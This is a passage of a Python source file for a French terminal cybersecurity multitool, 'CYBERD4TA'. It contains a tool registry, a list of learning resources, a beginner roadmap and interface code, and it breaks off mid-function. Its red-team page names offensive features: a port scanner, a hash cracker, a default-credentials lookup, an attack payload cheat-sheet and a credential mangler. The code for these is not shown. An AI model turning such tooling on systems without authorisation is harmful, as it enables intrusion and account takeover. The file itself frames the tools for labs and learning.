# ═══════════════════════ REGISTRE DES PAGES ═══════════════════════

class Tool:
    def __init__(self, name, desc, placeholder, run, xp=20, multiline=False, default=""):
        self.name = name
        self.desc = desc
        self.placeholder = placeholder
        self.run = run
        self.xp = xp
        self.multiline = multiline
        self.default = default


PAGES = [
    {
        "tab": "RESEAU · WEB",
        "title": "PAGE 1 · RESEAU · WEB · RECONNAISSANCE",
        "items": [
            Tool("DNS Records", "A · AAAA · CNAME · MX · NS · TXT · SOA · CAA", "exemple.com", tool_dns_records, 30),
            Tool("IP & Domain Lookup", "Resolution, DNS inverse, FAI, pays, ASN", "8.8.8.8 ou exemple.com", tool_ip_domain_lookup, 40),
            Tool("Email Security", "SPF · DKIM · DMARC · MTA-STS", "exemple.com", tool_email_security, 50),
            Tool("WHOIS / RDAP", "Registrar, dates, serveurs de noms", "exemple.com", tool_whois_rdap, 30),
            Tool("URL Analyzer", "Indices de phishing (analyse locale, sans visite)", "http://paypal.secure-login.xyz/verify", tool_url_analyzer, 35),
            Tool("Subnet Calculator", "CIDR, masque, plage IPv4, type", "192.168.1.0/24", tool_subnet_calc, 20),
            Tool("Port Scanner", "Scan TCP connect sur une cible (ports courants ou liste)", "exemple.com ou 192.168.1.1 ## 22,80,443", tool_port_scanner, 40),
        ],
    },
    {
        "tab": "CRYPTO · DONNEES",
        "title": "PAGE 2 · CRYPTO · MOTS DE PASSE · DONNEES",
        "items": [
            Tool("Hash Generator", "MD5 · SHA-1 · SHA-256 · SHA-384 · SHA-512", "texte a hasher", tool_hash_generator, 20),
            Tool("Hash Identifier", "MD5, SHA, bcrypt, Argon2…", "colle un hash", tool_hash_identifier, 20),
            Tool("Password Analyzer", "Entropie, temps de cassage, fuite (HIBP)", "mot de passe (analyse en local)", tool_password_analyzer, 25),
            Tool("Password Generator", "Mots de passe aleatoires (CSPRNG)", "longueur (8-64)", tool_password_generator, 15, default="20"),
            Tool("Encoder / Decoder", "Base64 · Hex · URL · ROT13", "texte a encoder ou decoder", tool_encoder_decoder, 15),
            Tool("Timestamp Converter", "Epoch · ms · µs · FILETIME ↔ date", "1700000000 ou 2026-11-05 10:00", tool_timestamp_converter, 15),
            Tool("TOTP Generator", "Codes 2FA (RFC 6238) depuis un secret Base32", "JBSWY3DPEHPK3PXP", tool_totp_generator, 30),
            Tool("HMAC Generator", "Signature HMAC · format : cle ## message", "ma-cle-secrete ## message a signer", tool_hmac_generator, 20),
            Tool("Passphrase Generator", "Phrases de passe memorisables (diceware)", "nombre de mots (4-12)", tool_passphrase_generator, 20, default="6"),
            Tool("Base Converter", "Decimal, hexadecimal, binaire, octal, ASCII", "255 ou 0xFF ou 0b11111111", tool_base_converter, 15),
            Tool("Cipher Lab", "Cesar (+ brute-force) et Vigenere, chiffrement et cassage", "texte ## decalage ## cle", tool_cipher_lab, 25),
        ],
    },
    {
        "tab": "CRACK · AVANCE",
        "title": "PAGE 3 · CRACK · ENCODAGE · OUTILS AVANCES",
        "items": [
            Tool("Hash Decoder / Cracker", "Identifie puis tente une attaque par dictionnaire local", "colle un hash (MD5, SHA-1, SHA-256…)", tool_hash_cracker, 45),
            Tool("JWT Decoder", "Decode un JSON Web Token : en-tete, payload, expiration", "eyJhbGciOi...", tool_jwt_decoder, 25),
            Tool("Log Analyzer", "Detecte brute-force / IP suspectes dans des logs · multi-lignes", "Colle des lignes de logs", tool_log_analyzer, 40, multiline=True),
            Tool("Security Headers", "Note tes en-tetes HTTP (CSP, HSTS…) · multi-lignes", "Colle la sortie de : curl -sI https://ton-site.fr", tool_security_headers, 35, multiline=True),
            Tool("Email Header Analyzer", "SPF/DKIM/DMARC, usurpation, chemin des serveurs · multi-lignes", "Colle les en-tetes complets du mail suspect", tool_email_header_analyzer, 45, multiline=True),
            Tool("IOC Extractor", "Extrait IP, URL, domaines, hashes, e-mails, CVE · multi-lignes", "Colle un rapport, un mail ou un log", tool_ioc_extractor, 35, multiline=True),
            Tool("CVSS v3.1 Calculator", "Score de severite d'une vulnerabilite (calcul officiel)", "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", tool_cvss_calculator, 40),
        ],
    },
    {
        "tab": "RED TEAM · OFFENSIF",
        "title": "PAGE 4 · RED TEAM · RECONNAISSANCE OFFENSIVE & OUTILS PENTEST",
        "items": [
            Tool("Subdomain Discovery", "Scan DNS actif : teste une liste de sous-domaines courants", "exemple.com", tool_subdomain_discovery, 45),
            Tool("Username / Email Permutator", "Genere des identifiants probables a partir d'un nom · OSINT", "Jean Dupont ## exemple.com", tool_username_permutator, 25),
            Tool("Default Credentials DB", "Identifiants par defaut connus (routeurs, cameras, services…)", "netgear, hikvision, mysql, raspberry…", tool_default_creds, 20),
            Tool("Payload Cheat-Sheet", "Charges utiles de base pour tests d'intrusion autorises", "xss, sqli, cmdi, lfi, ssti, xxe, nosqli", tool_payload_cheatsheet, 30),
            Tool("User-Agent Generator", "Chaines User-Agent courantes (desktop, mobile, bots)", "desktop, mobile, bot", tool_user_agent_generator, 15, default="desktop"),
            Tool("Methodologie Pentest", "Checklist par type de cible (web, api, reseau, wifi, cloud, phishing, iot)", "web, api, reseau, wifi, mobile, cloud, phishing, iot", tool_pentest_methodology, 20, default="web"),
            Tool("Ports & Services", "Reference des ports TCP/UDP courants", "22, ssh, smb, 3389…", tool_port_reference, 15),
            Tool("Credential Mangler", "Genere les variantes qu'un attaquant testerait en premier", "nomentreprise ou prenom", tool_credential_mangler, 25),
        ],
    },
    {
        "tab": "UTILITAIRES · NOUVEAU",
        "title": "PAGE 5 · UTILITAIRES · NOUVEAUTES v2",
        "items": [
            Tool("Morse Code", "Encode/decode automatique texte ↔ morse", "SOS ou ... --- ...", tool_morse_code, 15),
            Tool("Luhn Checksum Validator", "Verifie la structure d'un numero (carte, IMEI, SIRET…)", "4539 1488 0343 6467", tool_luhn_checker, 15),
            Tool("Chmod Calculator", "Octal ↔ symbolique Unix, bits setuid/setgid/sticky", "755 ou rwxr-xr--", tool_chmod_calculator, 15),
            Tool("Color Converter", "HEX ↔ RGB ↔ HSL, apercu couleur et contraste", "#FFB7C5 ou 255,183,197", tool_color_converter, 15),
            Tool("Regex Tester", "Teste un motif sur un texte, affiche les correspondances", "motif ## texte a tester", tool_regex_tester, 20, multiline=True),
            Tool("IPv6 Toolbox", "Compression, forme etendue, type d'adresse IPv6", "2001:0db8::ff00:42:8329", tool_ipv6_tool, 20),
            Tool("String Case Converter", "snake_case, kebab-case, camelCase, PascalCase, slug…", "Hello World Example", tool_string_case_converter, 15),
            Tool("Random MAC Generator", "Adresses MAC aleatoires, par vendeur ou totalement aleatoires", "vmware, virtualbox, docker, apple, cisco, raspberry", tool_mac_generator, 15, default="aleatoire"),
            Tool("JSON Formatter & Validator", "Valide, reformate et minifie un JSON · multi-lignes", "Colle un objet ou tableau JSON", tool_json_formatter, 20, multiline=True),
        ],
    },
    {
        "tab": "DEV · DONNEES",
        "title": "PAGE 6 · DEV · ENCODAGE · DONNEES DE TEST",
        "items": [
            Tool("UUID & Token Generator", "UUID v4, ULID horodatee, jetons surs (CSPRNG)", "nombre d'UUID (1-20)", tool_uuid_token, 15, default="1"),
            Tool("Hex Dump", "Dump hexadecimal du texte (facon hexdump -C) · hex ↔ texte", "texte a convertir (ou du hex a decoder)", tool_hexdump, 15),
            Tool("Text Entropy & Frequency", "Entropie de Shannon, composition et frequences", "un texte a analyser", tool_text_entropy, 15),
            Tool("Unicode Inspector", "Codepoint, hex, categorie et nom Unicode de chaque caractere", "café ☕ 42 — texte a inspecter", tool_unicode_inspector, 15),
            Tool("Data Size Converter", "Octets ↔ Kio/Mio/Gio ↔ Ko/Mo/Go ↔ bits", "1536 Mio ou 2.5 go ou 8 Mbit", tool_datasize, 15),
            Tool("Test Data Generator", "Lorem ipsum, e-mails, IP, noms, telephones fictifs", "lorem · mail · ip · nom · tel  (ex. « mail 5 »)", tool_testdata, 15, default="lorem"),
        ],
    },
]


# ═══════════════════════ RESSOURCES · APPRENDRE LA CYBERSECURITE ═══════════════════════
# Chaque lien : (nom, url, description, etiquette)

RESOURCES = [
    {
        "name": "Plateformes · type TryHackMe",
        "title": "PLATEFORMES D'ENTRAINEMENT · LABS GUIDES",
        "blurb": "Des parcours dans le navigateur, avec exercices et progression.",
        "links": [
            ("TryHackMe", "https://tryhackme.com", "Parcours guides et labs dans le navigateur : le plus simple pour debuter", "Freemium"),
            ("Root-Me", "https://www.root-me.org", "Challenges web, crypto, forensic, reseau, avec une grosse communaute FR", "FR · gratuit"),
            ("PortSwigger Web Security Academy", "https://portswigger.net/web-security", "Le meilleur cours gratuit sur les failles web, labs inclus", "Gratuit"),
            ("Hack The Box", "https://www.hackthebox.com", "Machines a pirater, pour passer au niveau superieur", "Freemium"),
            ("HTB Academy", "https://academy.hackthebox.com", "Modules de cours structures, comme TryHackMe mais plus poussee", "Freemium"),
            ("PentesterLab", "https://pentesterlab.com", "Exercices progressifs sur le web et la securite applicative", "Freemium"),
            ("Hacker101", "https://www.hackerone.com/hacker101", "Videos et CTF gratuits pour apprendre le bug bounty", "Gratuit"),
            ("CyberDefenders", "https://cyberdefenders.org", "Labs blue team : forensic, analyse de logs, reponse a incident", "Freemium"),
            ("LetsDefend", "https://letsdefend.io", "Simulateur de SOC : analyse d'alertes comme en entreprise", "Freemium"),
            ("Blue Team Labs Online", "https://blueteamlabs.online", "Defis d'investigation et de detection cote defense", "Freemium"),
        ],
    },
    {
        "name": "CTF & cibles vulnerables",
        "title": "CTF, WARGAMES & CIBLES VULNERABLES",
        "blurb": "Pratique legale : des cibles faites pour etre attaquees.",
        "links": [
            ("Hackropole (FCSC)", "https://hackropole.fr", "Archive des challenges du FCSC de l'ANSSI, avec solutions", "FR · gratuit"),
            ("picoCTF", "https://picoctf.org", "CTF pedagogique de Carnegie Mellon, tres progressif", "Gratuit"),
            ("OverTheWire", "https://overthewire.org/wargames/", "Wargames en SSH : Bandit est parfait pour apprendre le shell Linux", "Gratuit"),
            ("CryptoHack", "https://cryptohack.org", "Apprendre la cryptographie en la cassant", "Gratuit"),
            ("Cryptopals", "https://cryptopals.com", "Serie d'exercices pratiques pour casser de la vraie crypto", "Gratuit"),
            ("CTFtime", "https://ctftime.org", "Calendrier mondial des CTF et classement des equipes", "Gratuit"),
            ("Google CTF", "https://capturetheflag.withgoogle.com", "Le CTF de Google, avec les anciens challenges disponibles", "Gratuit"),
            ("HackThisSite", "https://www.hackthissite.org", "Un classique : missions de hacking web progressives", "Gratuit"),
            ("VulnHub", "https://www.vulnhub.com", "Machines virtuelles vulnerables a telecharger et attaquer chez toi", "Gratuit"),
            ("OWASP Juice Shop", "https://owasp.org/www-project-juice-shop/", "Boutique web volontairement vulnerable, ideale pour s'exercer", "Gratuit"),
            ("DVWA", "https://github.com/digininja/DVWA", "Appli web vulnerable a installer en local pour les bases", "Gratuit"),
            ("Malware Traffic Analysis", "https://www.malware-traffic-analysis.net", "Captures reseau reelles pour s'entrainer a l'analyse", "Gratuit"),
        ],
    },
    {
        "name": "Apprendre · cours & parcours",
        "title": "APPRENDRE · COURS, MOOC & FEUILLES DE ROUTE",
        "blurb": "Pour construire les bases dans le bon ordre.",
        "links": [
            ("roadmap.sh · Cyber Security", "https://roadmap.sh/cyber-security", "Feuille de route visuelle : quoi apprendre, dans quel ordre", "Gratuit"),
            ("SecNumAcademy (ANSSI)", "https://secnumacademy.gouv.fr", "MOOC francais gratuit sur les bases de la securite numerique", "FR · gratuit"),
            ("Cisco Skills for All", "https://skillsforall.com", "Cours courts gratuits, dont une intro a la cybersecurite", "Gratuit"),
            ("Cybrary", "https://www.cybrary.it", "Catalogue de cours et parcours de carriere cyber", "Freemium"),
            ("Hacksplaining", "https://www.hacksplaining.com", "Lecons interactives sur les vulnerabilites web courantes", "Gratuit"),
            ("Professor Messer", "https://www.professormesser.com", "Videos gratuites pour preparer Security+ et Network+", "Gratuit"),
            ("OpenSecurityTraining2", "https://p.ost2.fyi", "Cours universitaires gratuits : reverse, exploitation, reseau", "Gratuit"),
            ("Linux Journey", "https://linuxjourney.com", "Apprendre Linux pas a pas, du debutant a l'avance", "Gratuit"),
            ("Practical Networking", "https://www.practicalnetworking.net", "Les reseaux expliques clairement, base indispensable", "Gratuit"),
            ("Zeste de Savoir", "https://zestedesavoir.com", "Tutoriels francophones : reseau, Linux, programmation", "FR · gratuit"),
            ("Nmap Network Scanning", "https://nmap.org/book/", "Le livre de reference sur nmap, lisible en ligne", "Gratuit"),
            ("Kali Linux · documentation", "https://www.kali.org/docs/", "Prendre en main Kali et ses outils", "Gratuit"),
        ],
    },
    {
        "name": "References · documentation",
        "title": "REFERENCES · DOCUMENTATION & BASES DE CONNAISSANCES",
        "blurb": "Les sites que les pros ouvrent tous les jours.",
        "links": [
            ("OWASP Top 10", "https://owasp.org/www-project-top-ten/", "Les 10 risques majeurs des applications web", "Gratuit"),
            ("OWASP Cheat Sheet Series", "https://cheatsheetseries.owasp.org", "Bonnes pratiques concises : auth, XSS, JWT, mots de passe…", "Gratuit"),
            ("MITRE ATT&CK", "https://attack.mitre.org", "Matrice des tactiques et techniques des attaquants reels", "Gratuit"),
            ("HackTricks", "https://book.hacktricks.wiki", "Base de connaissances pentest / red team : exploitation, privesc, cloud", "Gratuit"),
            ("PayloadsAllTheThings", "https://github.com/swisskyrepo/PayloadsAllTheThings", "Recueil de techniques et payloads par type de faille", "Gratuit"),
            ("SecLists", "https://github.com/danielmiessler/SecLists", "Listes de mots, noms d'utilisateurs, chemins pour les tests", "Gratuit"),
            ("GTFOBins", "https://gtfobins.github.io", "Binaires Unix detournables pour l'elevation de privileges", "Gratuit"),
            ("LOLBAS", "https://lolbas-project.github.io", "L'equivalent de GTFOBins cote Windows", "Gratuit"),
            ("CWE (MITRE)", "https://cwe.mitre.org", "Catalogue des types de faiblesses logicielles", "Gratuit"),
            ("NVD (NIST)", "https://nvd.nist.gov", "Base officielle des CVE avec scores CVSS", "Gratuit"),
            ("CISA KEV", "https://www.cisa.gov/known-exploited-vulnerabilities-catalog", "Failles reellement exploitees : a patcher en priorite", "Gratuit"),
            ("CVSS · specification", "https://www.first.org/cvss/", "Specification officielle (voir l'outil CVSS Calculator)", "Gratuit"),
        ],
    },
    {
        "name": "Outils en ligne",
        "title": "OUTILS EN LIGNE · A CONNAITRE",
        "blurb": "Des services passifs et gratuits pour analyser sans rien attaquer.",
        "links": [
            ("CyberChef", "https://gchq.github.io/CyberChef/", "Le couteau suisse : encodage, chiffrement, analyse de donnees", "Gratuit"),
            ("Have I Been Pwned", "https://haveibeenpwned.com", "Verifie si ton e-mail apparait dans une fuite de donnees", "Gratuit"),
            ("VirusTotal", "https://www.virustotal.com", "Analyse de fichiers, URL et domaines par dizaines de moteurs", "Gratuit"),
            ("urlscan.io", "https://urlscan.io", "Analyse d'une page suspecte sans la visiter toi-meme", "Gratuit"),
            ("AbuseIPDB", "https://www.abuseipdb.com", "Reputation d'une adresse IP signalee par la communaute", "Gratuit"),
            ("SSL Labs", "https://www.ssllabs.com/ssltest/", "Teste la configuration TLS d'un site (note de A a F)", "Gratuit"),
            ("securityheaders.com", "https://securityheaders.com", "Note les en-tetes de securite HTTP d'un site", "Gratuit"),
            ("MXToolbox", "https://mxtoolbox.com", "Diagnostic DNS, mail, SPF, DKIM et listes noires", "Gratuit"),
            ("Shodan", "https://www.shodan.io", "Moteur de recherche des equipements exposes sur Internet", "Freemium"),
            ("crt.sh", "https://crt.sh", "Certificats transparents : trouve des sous-domaines d'un site", "Gratuit"),
            ("OSINT Framework", "https://osintframework.com", "Arborescence de ressources OSINT par categorie", "Gratuit"),
            ("Wireshark", "https://www.wireshark.org", "Analyseur de paquets de reference (et sa documentation)", "Gratuit"),
        ],
    },
    {
        "name": "Veille · actus & podcasts",
        "title": "VEILLE · ACTUALITES & PODCASTS",
        "blurb": "Reste a jour : les failles et les attaques evoluent chaque semaine.",
        "links": [
            ("CERT-FR", "https://www.cert.ssi.gouv.fr", "Alertes et avis de securite officiels (ANSSI)", "FR · gratuit"),
            ("NoLimitSecu", "https://www.nolimitsecu.fr", "Podcast francophone de securite informatique", "FR · gratuit"),
            ("ZATAZ", "https://www.zataz.com", "Actualite de la cybercriminalite en francais", "FR · gratuit"),
            ("Krebs on Security", "https://krebsonsecurity.com", "Enquetes journalistiques sur la cybercriminalite", "EN · gratuit"),
            ("The Hacker News", "https://thehackernews.com", "Actualite quotidienne : failles, malwares, incidents", "EN · gratuit"),
            ("BleepingComputer", "https://www.bleepingcomputer.com", "Actualite securite et guides de nettoyage de malwares", "EN · gratuit"),
            ("Dark Reading", "https://www.darkreading.com", "Actualite et analyses pour les professionnels", "EN · gratuit"),
            ("SANS Internet Storm Center", "https://isc.sans.edu", "Journal quotidien des menaces par des analystes", "EN · gratuit"),
            ("Schneier on Security", "https://www.schneier.com", "Le blog de Bruce Schneier : crypto, politique, societe", "EN · gratuit"),
            ("Darknet Diaries", "https://darknetdiaries.com", "Podcast : histoires vraies de hacking", "EN · gratuit"),
        ],
    },
    {
        "name": "Video · chaines YouTube",
        "title": "VIDEO · CHAINES YOUTUBE",
        "blurb": "Si un lien a bouge, cherche simplement le nom de la chaine sur YouTube.",
        "links": [
            ("Underscore_", "https://www.youtube.com/@Underscore_", "Documentaires et enquetes francophones sur le hacking", "FR"),
            ("NetworkChuck", "https://www.youtube.com/@NetworkChuck", "Reseau, Linux et cyber pour debutants, tres accessible", "EN"),
            ("The Cyber Mentor", "https://www.youtube.com/@TCMSecurityAcademy", "Cours complets de pentest (TCM Security)", "EN"),
            ("David Bombal", "https://www.youtube.com/@davidbombal", "Reseaux, hacking ethique et interviews d'experts", "EN"),
            ("HackerSploit", "https://www.youtube.com/@HackerSploit", "Tutoriels pentest et outils Kali, bien structures", "EN"),
            ("LiveOverflow", "https://www.youtube.com/@LiveOverflow", "Exploitation web et binaire expliquee avec pedagogie", "EN"),
            ("IppSec", "https://www.youtube.com/@ippsec", "Resolutions video de machines Hack The Box", "EN"),
            ("John Hammond", "https://www.youtube.com/@_JohnHammond", "CTF, analyse de malwares, actu offensive", "EN"),
            ("13Cubed", "https://www.youtube.com/@13Cubed", "Forensique numerique et reponse a incident", "EN"),
            ("Computerphile", "https://www.youtube.com/@Computerphile", "Informatique et crypto expliquees clairement", "EN"),
        ],
    },
    {
        "name": "France · institutions & aide",
        "title": "FRANCE · INSTITUTIONS, ASSISTANCE & CONFORMITE",
        "blurb": "Quand on est victime, ou quand on veut des guides officiels en francais.",
        "links": [
            ("ANSSI", "https://cyber.gouv.fr", "L'agence nationale : guides, publications, bonnes pratiques", "FR · gratuit"),
            ("Cybermalveillance.gouv.fr", "https://www.cybermalveillance.gouv.fr", "Assistance aux victimes, diagnostic et prevention", "FR · gratuit"),
            ("CNIL", "https://www.cnil.fr", "Donnees personnelles, RGPD, notifications de violation", "FR · gratuit"),
            ("FCSC", "https://fcsc.fr", "Challenge national annuel de cybersecurite de l'ANSSI", "FR · gratuit"),
            ("CERT-FR", "https://www.cert.ssi.gouv.fr", "Alertes de securite et bulletins sur les vulnerabilites", "FR · gratuit"),
            ("Signal Spam", "https://www.signal-spam.fr", "Signaler les spams et tentatives de phishing recus", "FR · gratuit"),
            ("Internet-signalement.gouv.fr", "https://www.internet-signalement.gouv.fr", "Portail officiel de signalement des contenus illicites", "FR · gratuit"),
            ("Pix", "https://pix.fr", "Evaluer et certifier ses competences numeriques", "FR · gratuit"),
        ],
    },
]

# Parcours conseille : (etape, description, outils de CYBERD4TA lies a l'etape)
ROADMAP = [
    ("Les bases", "Reseau (TCP/IP, DNS, HTTP), ligne de commande Linux, un peu de Python ou Bash.",
     "Subnet Calculator · Ports & Services · DNS Records"),
    ("Premiers pas guides", "TryHackMe (Pre Security) puis OverTheWire Bandit pour manipuler un vrai shell.",
     "Encoder / Decoder · Base Converter · Timestamp Converter"),
    ("Le web", "PortSwigger Web Security Academy, puis OWASP Juice Shop ou DVWA en local.",
     "Security Headers · URL Analyzer · Payload Cheat-Sheet"),
    ("Crypto & mots de passe", "CryptoHack, comprendre hash, sel, chiffrement symetrique et asymetrique.",
     "Hash Generator · Cipher Lab · Password Analyzer · Hash Decoder / Cracker"),
    ("CTF", "Root-Me, picoCTF, Hackropole ; trouve des evenements sur CTFtime.",
     "Hash Identifier · JWT Decoder · IOC Extractor"),
    ("Specialisation", "Red team (HTB, PentesterLab) ou blue team / SOC (CyberDefenders), DFIR, GRC.",
     "Log Analyzer · Email Header Analyzer · CVSS v3.1 Calculator · Methodologie Pentest"),
    ("Certifications (optionnel)", "Security+ pour le socle, eJPT ou PNPT pour le pentest, BTL1 en blue team, OSCP ensuite.",
     ""),
]


def _short_url(u):
    return re.sub(r"^https?://(www\.)?", "", u).rstrip("/")


def open_link(xp_key, name, url):
    """Ouvre le lien dans le navigateur par defaut ; l'adresse reste affichee."""
    print()
    cprint(say("info", f"Ouverture de {name}"))
    cprint(f"{MID}{url}{RESET}")
    try:
        opened = webbrowser.open(url, new=2)
    except Exception:
        opened = False
    if not opened:
        cprint(say("warn", "Navigateur non lance : copie l'adresse ci-dessus."))
    award_xp(f"Ressources · {xp_key}", 10)
    time.sleep(1.2)


def draw_roadmap():
    inner = content_w() - 2
    title = f" {BOLD}{MID}PARCOURS DEBUTANT · 7 ETAPES{RESET}"
    lines = [title, f" {DIM}Un ordre conseille, avec les outils de CYBERD4TA pour pratiquer a chaque etape.{RESET}", "SEP"]
    for i, (step, text, tools) in enumerate(ROADMAP):
        lines.append(f" {BOLD}{LIGHT}{i + 1:>2}{RESET}  {WHITE}{step}{RESET}")
        lines.append(f"     {DIM}{fit(text, inner - 6)}{RESET}")
        if tools:
            lines.append(f"     {MID}▸ ici : {fit(tools, inner - 14)}{RESET}")
    lines.append("SEP")
    lines.append(f" {WARN}[!] Entraine-toi uniquement sur des labs, des CTF ou tes propres machines.{RESET}")
    lines.append(f"     {DIM}Tester un systeme sans autorisation est illegal (Code penal, art. 323-1 et suivants).{RESET}")
    return box(lines, inner)


def show_roadmap():
    clear()
    draw_header(None)
    print()
    decode_reveal(center_block(draw_roadmap()))
    award_xp("Ressources · Parcours", 10)
    pause()


def search_resources(query):
    """Recherche multi-mots : tous les mots doivent apparaitre (nom, url, description, etiquette, rubrique)."""
    terms = [t for t in query.lower().split() if t]
    hits = []
    for c in RESOURCES:
        for link in c["links"]:
            name, url, desc, tag = link
            hay = f"{name} {url} {desc} {tag} {c['name']}".lower()
            if terms and all(t in hay for t in terms) and link not in hits:
                hits.append(link)
    return hits


def _read_key(fd=None):
    """Lit UNE touche sans echo. Retourne un caractere, ou ENTER / BACKSPACE / ESC / EOF
    (ou "" pour une touche ignoree : fleches, F1…)."""
    if IS_WINDOWS:
        import msvcrt
        ch = msvcrt.getwch()
        if ch in ("\x00", "\xe0"):
            msvcrt.getwch()  # touche speciale : on consomme le 2e code et on ignore
            return ""
        if ch in ("\r", "\n"):
            return "ENTER"
        if ch == "\x08":
            return "BACKSPACE"
        if ch == "\x03":
            raise KeyboardInterrupt
        if ch == "\x1a":
            return "EOF"
        if ch == "\x1b":
            return "ESC"
        return ch if ch >= " " else ""
    import select
    b = os.read(fd, 1)
    if not b:
        return "EOF"
    c = b[0]
    if c in (10, 13):
        return "ENTER"
    if c in (8, 127):
        return "BACKSPACE"
    if c == 3:
        raise KeyboardInterrupt
    if c == 4:
        return "EOF"
    if c == 27:
        if select.select([fd], [], [], 0.03)[0]:  # sequence (fleches…) : on la consomme
            n = os.read(fd, 1)
            if n in (b"[", b"O"):
                while select.select([fd], [], [], 0.03)[0]:
                    k = os.read(fd, 1)
                    if k and 0x40 <= k[0] <= 0x7e:
                        break
            return ""
        return "ESC"
    if c < 32:
        return ""
    if c >= 0xC0:
        b += os.read(fd, 1 if c < 0xE0 else 2 if c < 0xF0 else 3)
    return b.decode("utf-8", errors="ignore")


def search_bar():
    """Vraie barre de recherche encadree : la saisie est lue touche par touche et
    redessinee DANS le cadre (plus de dependance au curseur de input())."""
    inner = content_w() - 2
    p = margin()
    title = " RECHERCHE "
    top = (f"{DARK}╭──{RESET}{BOLD}{LIGHT}{title}{RESET}"
           f"{DARK}{'─' * max(0, inner - 2 - len(title))}╮{RESET}")
    mid = f"{DARK}│{RESET}{' ' * inner}{DARK}│{RESET}"
    bot = f"{DARK}╰{'─' * inner}╯{RESET}"
    sys.stdout.write(f"{p}{top}\n{p}{mid}\n{p}{bot}\n")
    sys.stdout.flush()
    _move_up(2)

    # Sortie redirigee / pas un vrai terminal : saisie classique
    if not (sys.stdin.isatty() and sys.stdout.isatty()):
        try:
            return input(p + f"{DARK}│{RESET} {LIGHT}⌕ {RESET}")
        finally:
            sys.stdout.write("\n")
            sys.stdout.flush()

    max_len = max(1, inner - 5)
    text = ""

    def render():
        pad = max(0, inner - 3 - len(text))
        sys.stdout.write(f"\r{p}{DARK}│{RESET} {LIGHT}⌕ {RESET}{text}{' ' * pad}{DARK}│{RESET}")
        sys.stdout.write(f"\r\033[{len(p) + 4 + len(text)}C")
        sys.stdout.flush()

    fd, old = None, None
    if not IS_WINDOWS:
        try:
            import termios
            import tty
            fd = sys.stdin.fileno()
            old = termios.tcgetattr(fd)
            tty.setcbreak(fd)
        except Exception:  # termios indisponible (environnement exotique) : saisie classique
            try:
                return input(p + f"{DARK}│{RESET} {LIGHT}⌕ {RESET}")
            finally:
                sys.stdout.write("\n")
                sys.stdout.flush()
    try:
        render()
        while True:
            key = _read_key(fd)
            if key == "ENTER":
                break
            if key == "ESC":
                text = ""
                break
            if key == "EOF":
                raise EOFError
            if key == "BACKSPACE":
                text = text[:-1]
            elif len(key) == 1 and len(text) < max_len:
                text += key
            else:
                continue
            render()
    finally:
        if old is not None:
            import termios
            termios.tcsetattr(fd, termios.TCSADRAIN, old)
        # on descend sous le cadre (ligne du milieu -> bordure -> ligne libre)
        sys.stdout.write("\r\n\n")
        sys.stdout.flush()
    return text


# ═══════════════════════ MOTEUR / MENU ═══════════════════════

def draw_tabs(page_idx):
    def build(short):
        parts = []
        for i, p in enumerate(PAGES):
            name = p["tab"].split()[0] if short else p["tab"]
            label = f" {name} "
            if i == page_idx:
                parts.append(f"\033[48;5;255m\033[38;5;0m{BOLD}{label}{RESET}")
            else:
                parts.append(f"{DARK}{label}{RESET}")
        return f"{DIM}│{RESET}".join(parts)

    line = build(False)
    if vlen(line) > term_size()[0] - 2:
        line = build(True)
    cprint(line)
    cprint(f"{DIM}{'─' * content_w()}{RESET}")


def draw_header(page_idx=None):
    """Banniere + titre + onglets : affiches sur TOUS les ecrans, centres.
    Le logo est balaye par un trait de lumiere a chaque affichage : jamais
    totalement fige, meme en pleine utilisation d'un outil."""
    print()
    banner_sweep()
    cprint(f"{DARK}{PETAL}{BLOSSOM}{PETAL}{RESET} {BOLD}{LIGHT}CYBERSECURITY MULTITOOL{RESET} "
           f"{DIM}•{RESET} {MID}v{VERSION} PYTHON{RESET} {DARK}{PETAL}{BLOSSOM}{PETAL}{RESET} "
           f"{DIM}by{RESET} {MID}datz{RESET}")
    cprint(f"{DIM}{'─' * content_w()}{RESET}")
    if page_idx is not None:
        draw_tabs(page_idx)


def breadcrumb(page_idx, extra=None):
    """Fil d'Ariane moderne affiche au-dessus du menu : CYBERD4TA ▸ page ▸ extra."""
    parts = [f"{BOLD}{LIGHT}CYBERD4TA{RESET}"]
    if page_idx is not None:
        parts.append(PAGES[page_idx]["tab"])
    if extra:
        parts.append(extra)
    sep = f" {DIM}▸{RESET} "
    cprint(sep.join(
        p if p.startswith("\033") else f"{DIM}{p}{RESET}" for p in parts
    ))


def global_search(query):
    """Recherche un mot-cle dans le nom et la description de TOUS les outils,
    toutes pages confondues (barre de recherche globale, navigation moderne)."""
    q = query.strip().lower()
    hits = []
    for pi, page in enumerate(PAGES):
        for ti, t in enumerate(page["items"]):
            if q in t.name.lower() or q in t.desc.lower():
                hits.append((pi, ti, t))
    return hits


def _status_bar_text(pct_override=None):
    inner = content_w() - 2
    rank = rank_for(State.xp)
    nxt = next(((th, nm) for th, nm in RANKS if th > State.xp), None)
    left = f" {LIGHT}♦{RESET} {BOLD}{WHITE}{rank}{RESET} {DIM}·{RESET} {LIGHT}{State.xp} XP{RESET}"
    if nxt:
        prev_th = max(th for th, _ in RANKS if th <= State.xp)
        target_pct = (State.xp - prev_th) / (nxt[0] - prev_th)
        pct = target_pct if pct_override is None else min(pct_override, target_pct)
        filled = int(20 * pct)
        right = f"{MID}[{'█' * filled}{'░' * (20 - filled)}]{RESET} {DIM}{int(pct * 100):>3}% → {nxt[1]} {RESET}"
    else:
        right = f"{OK}RANG MAXIMUM {RESET}" if pct_override is None or pct_override >= 1 else f"{MID}[{'█' * int(20 * pct_override)}{'░' * (20 - int(20 * pct_override))}]{RESET}"
    gap = max(1, inner - vlen(left) - vlen(right))
    return box([left + " " * gap + right], inner, title="TABLEAU DE BORD · by datz")


def status_bar():
    return _status_bar_text()


def animate_status_bar(frames=16, delay=0.03):
    """La barre d'XP se remplit a chaque retour au tableau de bord, au lieu
    de s'afficher pleine instantanement."""
    block0 = center_block(_status_bar_text(0))
    h = len(block0.split("\n"))
    sys.stdout.write("\n".join(block0.split("\n")) + "\n")
    sys.stdout.flush()
    for f in range(1, frames + 1):
        pct = f / frames
        block = center_block(_status_bar_text(pct))
        _move_up(h)
        for l in block.split("\n"):
            sys.stdout.write("\033[2K" + l + "\n")
        sys.stdout.flush()
        time.sleep(delay)


EXPORT_DIR = os.path.join(os.path.expanduser("~"), "cyberd4ta_exports")


def copy_to_clipboard(text):
    """Copie du texte dans le presse-papiers (sans dependance). Retourne bool."""
    data = text.encode("utf-8", errors="replace")
    if IS_WINDOWS:
        cmds = [["clip"]]
    elif sys.platform == "darwin":
